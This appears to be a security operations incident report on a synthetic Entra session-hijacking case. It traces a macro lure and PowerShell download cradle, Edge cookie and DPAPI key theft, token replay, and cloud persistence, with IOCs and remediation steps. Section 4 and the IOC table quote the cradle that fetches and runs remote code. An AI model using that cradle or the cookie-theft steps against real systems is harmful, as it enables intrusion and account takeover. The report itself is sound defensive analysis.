claasass---
incident_id: IR-2026-0527-001
title: Entra Session Hijacking via Browser Cookie Theft
subject_user: jordan.miller@contoso.com
subject_user_objectid: 8c4a9e22-1f7b-4d3a-9c61-2a7e5f0b3d44
subject_host: FIN-WS-0427.contoso.com
incident_date: 2026-05-27
report_date: 2026-05-28
severity: High
status: Contained pending eradication
analyst: SOC / Threat Intel
data_sources:
  - sample/sysmon_session_hijack.json
  - sample/azure_signin_logs.json
  - sample/azure_audit_logs.json
  - sample/azure_risk_detections.json
---

# Incident Response Report — Entra Session Hijacking via Browser Cookie Theft

> **Investigation scope:** synthetic telemetry in `sample/` covering one subject
> (`jordan.miller@contoso.com` / `FIN-WS-0427`) over a ~90-minute window on 2026-05-27.
> Findings below are derived from raw event fields. The datasets also carry
> `RuleName`/`_comment` annotations that pre-label each step; these were used only to
> *validate* conclusions and would **not** be present in production telemetry.

---

## 1. Executive Summary

On **2026-05-27**, the finance workstation **FIN-WS-0427** was compromised by an infostealer
delivered through a malicious Office document. Within ~67 seconds the malware harvested the
user's **Microsoft Edge session cookies** — including the Entra/Azure authentication artifacts
(`ESTSAUTH`, `ESTSAUTHPERSISTENT`, `x-ms-RefreshTokenCredential`) and the DPAPI key needed to
decrypt them — and exfiltrated them to attacker infrastructure.

Approximately **37 minutes later**, the adversary **replayed the stolen session token** from a
foreign IP (`45.86.230.14`, Amsterdam, ASN 209854) and accessed Microsoft 365 **without any MFA
challenge** — the token already carried a satisfied MFA claim. Entra ID Protection flagged the
event as `anomalousToken` (high). The attacker then accessed SharePoint and established **cloud
persistence that survives a password reset**: a rogue Authenticator method, an illicit OAuth
grant, and an inbox rule to suppress security notifications.

| | |
|---|---|
| **Severity** | High |
| **Confirmed** | Endpoint cookie theft; token replay from foreign infrastructure; cloud persistence established |
| **Current exposure** | Rogue MFA method + OAuth grant + inbox rule remain active until eradicated. Mailbox and SharePoint files are accessible to the attacker via the OAuth app **independent of the user's password**. |
| **Immediate priority** | Revoke refresh tokens/sessions **before** password reset, then remove all three persistence mechanisms. |

---

## 2. Scope & Subject

| Attribute | Value |
|---|---|
| User | Jordan Miller — `jordan.miller@contoso.com` |
| User objectId | `8c4a9e22-1f7b-4d3a-9c61-2a7e5f0b3d44` |
| Host | `FIN-WS-0427.contoso.com` (Hybrid Azure AD joined; deviceId `d9117a3e-6b54-4c08-bf21-0e2a9c7d4b88`) |
| Internal IP | `10.42.17.83` |
| Corporate egress (NAT) IP | `203.0.113.45` (Seattle, US) |

**Established baseline (known-good).** At **13:58:22** the same user signed in interactively from
the corporate network (`203.0.113.45`, Seattle) on a **managed, compliant, Hybrid-joined** device,
completing **real password + Microsoft Authenticator MFA** (`riskState: none`). This sign-in
created session **`f3a9c1d4-7e82-4b65-a0d3-19c7e4b8f201`** — the same session ID later abused by
the attacker, which is the pivot point of the entire case.

---

## 3. Unified Timeline (UTC, 2026-05-27)

All 19 source events, normalized and merged. `SM`=Sysmon, `SI`=Sign-in, `RD`=Risk detection, `AU`=Audit.

| Time | Src | Event | Detail |
|---|---|---|---|
| 13:58:22 | SI | Interactive sign-in (baseline) | Seattle `203.0.113.45`, managed device, MFA done, session `f3a9c1d4…`, risk none |
| 14:32:11 | SM | EID 1 Process Create | `WINWORD.EXE` opens `Invoice_Q2_Reconciliation.docm` (PID 4821) |
| 14:32:48 | SM | EID 1 Process Create | `WINWORD` → `powershell.exe -enc …` (PID 7720) |
| 14:32:49 | SM | EID 22 DNS Query | `cdn-teams-update.com` → 185.220.101.47 |
| 14:32:50 | SM | EID 3 Network Connect | PS → `185.220.101.47:443` (payload download) |
| 14:33:02 | SM | EID 11 File Create | drops `%APPDATA%\MSTeamsUpdate.exe` |
| 14:33:05 | SM | EID 1 Process Create | `MSTeamsUpdate.exe --silent --profile Default` (PID 9044) |
| 14:33:07 | SM | EID 10 Process Access | `MSTeamsUpdate.exe` → `msedge.exe` (GrantedAccess `0x1410`) |
| 14:33:09 | SM | EID 11 File Create | copies Edge `Network\Cookies` → `~edge_net_cookies.db` |
| 14:33:09 | SM | EID 11 File Create | copies Edge `Local State` → `~edge_localstate.json` (DPAPI key) |
| 14:33:14 | SM | EID 11 File Create | `harvest_FIN-WS-0427.zip` |
| 14:33:18 | SM | EID 3 Network Connect | exfil → `91.215.85.39:443` (`api.metrics-collector.net`) |
| **— ~37 min gap —** | | | *offline cookie decryption + setup of replay infrastructure* |
| 15:10:33 | SI | **Token replay sign-in** | `45.86.230.14` Amsterdam ASN209854, non-interactive, PRT, MFA satisfied by token claim, **session `f3a9c1d4…` reused**, risk high |
| 15:14:02 | RD | Risk: `anomalousToken` (high) | "issued IP / presented IP inconsistent — possible token replay" |
| 15:14:05 | RD | Risk: `unfamiliarFeatures` (medium) | new IP/ASN/Country/Device |
| 15:18:51 | SI | Token replay → SharePoint | same session/IP, `Office 365 SharePoint Online` |
| 15:22:47 | AU | **User registered security info** | rogue Microsoft Authenticator, device `SM-G991B`, from `45.86.230.14` |
| 15:25:13 | AU | **Consent to application** | "PDF Cloud Sync" — `Mail.ReadWrite, Files.Read.All, offline_access` |
| 15:27:55 | AU | **New-InboxRule "Clean Up"** | deletes mail matching `security info;authenticator;sign-in;verification;unusual activity` |

The **37-minute gap** between exfil (14:33:18) and replay (15:10:33) is consistent with the
adversary decrypting the AES-GCM-protected cookie values offline (using the stolen `Local State`
key) and standing up replay infrastructure before reusing the session — not an automated, inline
attack.

---

## 4. Phase 1 — Endpoint Compromise (Sysmon)

**Process lineage** (linked by `ProcessGuid`):

```
explorer.exe (6312)
└─ WINWORD.EXE (4821)  ── opens Invoice_Q2_Reconciliation.docm
   └─ powershell.exe (7720)  ── -nop -w hidden -enc <base64>
      └─ MSTeamsUpdate.exe (9044)  ── %APPDATA%, masquerades as "Microsoft Teams Update"
```

**Decoded PowerShell** (`-enc` payload, base64/UTF-16LE):

```powershell
IEX (New-Object Net.WebClient).DownloadString('https://cdn-teams-update.com/u.ps1')
```

This download cradle is corroborated by the EID 22 DNS query and EID 3 connection to
`185.220.101.47:443` immediately after.

**Cookie-theft mechanics:**
- **EID 10 Process Access** (14:33:07): `MSTeamsUpdate.exe` opens `msedge.exe` with
  `GrantedAccess 0x1410` (read-memory rights) — browser credential access.
- **EID 11** (14:33:09 ×2): staged copies of the Edge **`…\Default\Network\Cookies`** SQLite DB
  (holds the Entra `ESTSAUTH*` / `x-ms-RefreshTokenCredential` cookies) **and** the
  **`…\User Data\Local State`** file (holds `os_crypt.encrypted_key`, the AES key to decrypt the
  cookie values). Taking both is what makes the cookies usable off-host.
- **EID 11** (14:33:14): collection archive `harvest_FIN-WS-0427.zip`.
- **EID 3** (14:33:18): exfil to `91.215.85.39:443` (`api.metrics-collector.net`).

**ATT&CK (derived):** T1566.001 Spearphishing Attachment → T1059.001 PowerShell → T1105 Ingress
Tool Transfer → T1555.003 Credentials from Web Browsers + **T1539 Steal Web Session Cookie** →
T1560.001 Archive Collected Data → T1567.002 Exfiltration to Cloud Storage.

---

## 5. Phase 2 — Identity Abuse / Token Replay (Entra)

The **15:10:33** sign-in (`id 9f3c1b78…`) is the payoff of the stolen cookie. Evidence it is a
**replay, not a legitimate login**:

| Signal | Baseline (13:58) | Replay (15:10) | Significance |
|---|---|---|---|
| `isInteractive` | `true` | **`false`** | No human at keyboard |
| `incomingTokenType` | — | **`primaryRefreshToken`** | Pre-existing token presented, not fresh creds |
| MFA | Password + Authenticator performed | **"satisfied by claim in the token"** | **No MFA challenge** — token carried the claim |
| `ipAddress` | 203.0.113.45 (Seattle) | **45.86.230.14 (Amsterdam, ASN 209854)** | Impossible travel vs. 72 min earlier |
| `deviceDetail.deviceId` | `d9117a3e…` (managed/compliant) | **empty / unmanaged / non-compliant** | Not a corporate device |
| `sessionId` | `f3a9c1d4…` | **`f3a9c1d4…` (identical)** + Root Key Identifier | Same session as the legitimate 13:58 login = stolen cookie |
| `riskState` | none | **atRisk / high** | — |

**Corroborating risk detections** (Entra ID Protection, both tied to `requestId 9f3c1b78…`):
- `anomalousToken` **(high)** — *"Token characteristics (issued IP, presented IP) are inconsistent
  with normal usage; possible token replay."* This is the single highest-fidelity identity signal
  for session hijacking.
- `unfamiliarFeatures` **(medium)** — new IP, ASN, Country, Device vs. behavioral baseline.

At **15:18:51** the same session pivoted to **SharePoint Online** (data access).

**ATT&CK:** T1550.004 Use Alternate Authentication Material: Web Session Cookie; T1078.004 Valid
Accounts: Cloud Accounts.

---

## 6. Phase 3 — Persistence & Defense Evasion (Entra Audit)

All three actions were initiated by `jordan.miller` **from the attacker IP `45.86.230.14`**, and
the first two share `correlationId e2a7d4c0…` with the 15:10 replay sign-in:

1. **15:22:47 — Rogue MFA registration** (`User registered security info`): a Microsoft
   Authenticator on attacker device **`SM-G991B`**. Gives the attacker an independent MFA factor.
   *(T1098.005 Device Registration.)*
2. **15:25:13 — Illicit OAuth consent** (`Consent to application`): app **"PDF Cloud Sync"**
   (SP `c1d0e9f8-a7b6-4c5d-8e3f-2a1b0c9d8e7f`, `app.pdf-cloud-sync.io`) granted
   **`Mail.Read, Mail.ReadWrite, Files.Read.All, offline_access, User.Read`**. The
   `offline_access` scope yields a long-lived refresh token. *(T1098.003 Additional Cloud Roles /
   illicit consent grant.)*
3. **15:27:55 — Inbox rule "Clean Up"** (`New-InboxRule`): auto-deletes (and marks read) mail
   containing `security info;authenticator;sign-in;verification;unusual activity` — suppressing the
   very notifications that would alert the user to items 1–2. *(T1564.008 Email Hiding Rules — the
   analytic analog of the ShinyHunters "ToogleBox Recall" technique.)*

> **Critical:** Items 1 and 2 **survive a password reset.** Credential reset alone does **not**
> remediate this incident.

---

## 7. Correlation Analysis (how the sources were joined)

| Join | Key(s) | What it links |
|---|---|---|
| Within Entra | `sessionId f3a9c1d4…` | Baseline sign-in ↔ both hijack sign-ins (proves the *same* session was reused) |
| Within Entra | `correlationId e2a7d4c0…` | Replay sign-in ↔ risk detections ↔ MFA registration ↔ OAuth consent |
| Within Entra | `correlationId a18c5e2b…` | SharePoint sign-in ↔ inbox-rule audit event |
| Within Entra | `requestId 9f3c1b78…` | Risk detections ↔ the exact sign-in record `id` |
| Identity across all | `userPrincipalName` / `userId 8c4a9e22…` | Ties endpoint user `CONTOSO\jordan.miller` to all Entra activity |
| Host | `FIN-WS-0427` | Sysmon `Computer` ↔ Entra baseline `deviceDetail.displayName` |

**Caveats and limits:**
- **No field directly bridges Sysmon ↔ Entra.** The link is *causal*: the cookie stolen at
  14:33 is the artifact replayed at 15:10, but that cookie/token value never appears literally in
  both datasets. The cross-boundary correlation rests on **same user + same device + temporal
  ordering** (theft precedes replay) plus the matching `sessionId` carried inside the stolen cookie.
- **NAT/IP mismatch:** the workstation is `10.42.17.83` (private) in Sysmon but `203.0.113.45`
  (public egress) in Entra — these are the *same host* and will **not** string-match. Any IP-based
  pivot must account for NAT translation; do not expect endpoint and identity IPs to equate.
- The attacker IP `45.86.230.14` appears **only** in Entra (never on the endpoint), consistent with
  off-host replay rather than continued activity from FIN-WS-0427.

---

## 8. Impact Assessment

| Area | Finding |
|---|---|
| **Credentials/session** | Live Entra session cookie + primary refresh token stolen and replayed |
| **Endpoint** | `MSTeamsUpdate.exe` resident in `%APPDATA%`; staged artifacts in `%TEMP%` |
| **Data staged on host** | `harvest_FIN-WS-0427.zip` (browser cookie/credential material) exfiltrated to `91.215.85.39` |
| **M365 resources accessed** | Exchange Online (15:10) and SharePoint Online (15:18) under the hijacked session |
| **Standing persistence** | (1) rogue Authenticator `SM-G991B`; (2) OAuth app "PDF Cloud Sync" with mailbox read/write + file read + offline_access; (3) inbox rule "Clean Up" |
| **Survives password reset?** | **Yes** — the OAuth grant and rogue MFA do. Token revocation + grant removal are required. |
| **Mailbox/file exposure** | Ongoing via the OAuth app until consent is revoked, regardless of password state |

---

## 9. Indicators of Compromise

### Host / File
| Indicator | Type |
|---|---|
| `C:\Users\jordan.miller\AppData\Roaming\MSTeamsUpdate.exe` | Dropped payload (masquerades as "Microsoft Teams Update") |
| SHA256 `7E6D5C4B3A2918F7E6D5C4B3A2918F7E6D5C4B3A2918F7E6D5C4B3A2918F7E6D` | MSTeamsUpdate.exe |
| `C:\Users\jordan.miller\Downloads\Invoice_Q2_Reconciliation.docm` | Malicious lure (SHA256 `2F1A9B0C…3F2A`) |
| `…\AppData\Local\Temp\~edge_net_cookies.db` | Staged cookie DB copy |
| `…\AppData\Local\Temp\~edge_localstate.json` | Staged DPAPI key copy |
| `…\AppData\Local\Temp\harvest_FIN-WS-0427.zip` | Exfil archive |
| PowerShell: `IEX (New-Object Net.WebClient).DownloadString('https://cdn-teams-update.com/u.ps1')` | Download cradle |

### Network
| Indicator | Context |
|---|---|
| `cdn-teams-update.com` / `185.220.101.47` | Payload download (`/u.ps1`) |
| `api.metrics-collector.net` / `91.215.85.39` | Exfiltration endpoint |
| `45.86.230.14` (ASN **209854**, Amsterdam NL) | Token-replay source |

### Identity
| Indicator | Context |
|---|---|
| Rogue MFA device `SM-G991B` | Attacker Authenticator registered 15:22 |
| OAuth app **"PDF Cloud Sync"**, SP `c1d0e9f8-a7b6-4c5d-8e3f-2a1b0c9d8e7f`, reply `https://app.pdf-cloud-sync.io` | Illicit consent (Mail.ReadWrite, Files.Read.All, offline_access) |
| Inbox rule **"Clean Up"** | Hides security/MFA notification mail |
| Reused `sessionId f3a9c1d4-7e82-4b65-a0d3-19c7e4b8f201` | Hallmark of the session-cookie replay |

---

## 10. Containment, Eradication & Recovery

**Order matters — revoke tokens before resetting the password, or the attacker's existing refresh token keeps working.**

1. **Revoke sessions/tokens first.** `Revoke-AzureADUserAllRefreshToken -ObjectId 8c4a9e22-…`
   (or Graph `invalidateAllRefreshTokens`); enable **Continuous Access Evaluation** so revocation
   takes near-real-time effect.
2. **Remove rogue MFA method** `SM-G991B` (Authentication methods → delete), then review all
   registered methods for the user.
3. **Revoke the OAuth grant and disable/delete the service principal** "PDF Cloud Sync"
   (`c1d0e9f8…`); audit tenant-wide for any other consents to this app/publisher.
4. **Delete the inbox rule "Clean Up"** and inspect for additional forwarding/hiding rules.
5. **Isolate `FIN-WS-0427`**, remove `MSTeamsUpdate.exe` + Temp artifacts, and re-image if a full
   stealer scope can't be confirmed.
6. **Reset the user's password** *after* steps 1–4; require fresh MFA re-registration from a
   trusted device.
7. **Hunt for lateral spread:** search all users for sign-ins from `45.86.230.14`/ASN 209854,
   consents to "PDF Cloud Sync", inbox rules matching the "Clean Up" pattern, and other hosts
   contacting `cdn-teams-update.com` or `api.metrics-collector.net`.

---

## 11. Detection Gaps & Recommendations

1. **Phishing-resistant MFA (FIDO2 / passkeys)** — token theft + replay defeats push/OTP MFA;
   bound credentials break the cookie-replay path.
2. **Conditional Access token protection / sign-in frequency** — bind tokens to the device and
   shorten session lifetime so a stolen cookie expires fast.
3. **Block unmanaged-device token use** — the replay had an **empty `deviceId`**; require
   compliant/Hybrid-joined devices for M365 resource access.
4. **Alert on `anomalousToken`** Identity Protection detections as P1, and auto-revoke session on
   high risk.
5. **Alert on MFA registration from a new ASN/IP** within N minutes of a risky sign-in
   (the 15:10→15:22 pattern here).
6. **Alert on OAuth consent to unverified publishers** with mail/file scopes; default to
   admin-consent-required.
7. **Endpoint:** detect non-browser processes opening `msedge.exe`/`chrome.exe` memory (EID 10) or
   reading `…\Network\Cookies` + `Local State`; alert on Office spawning `powershell -enc`.

---

## Appendix — Verification performed

- All four `sample/*.json` parsed cleanly; **19 events** total reconciled into the timeline.
- `-enc` payload decoded to the `cdn-teams-update.com/u.ps1` cradle, matching the EID 22/EID 3
  download indicators.
- Every claim above cites a specific source record (event id / `ProcessGuid` / `correlationId`).
- IOC table values round-trip against the raw source files (no invented indicators).
- Threat-actor context cross-referenced with `analysis/ti-2026-05-28_shinyhunters_Opus.md`
  (token theft + MFA persistence + email-hiding tradecraft).
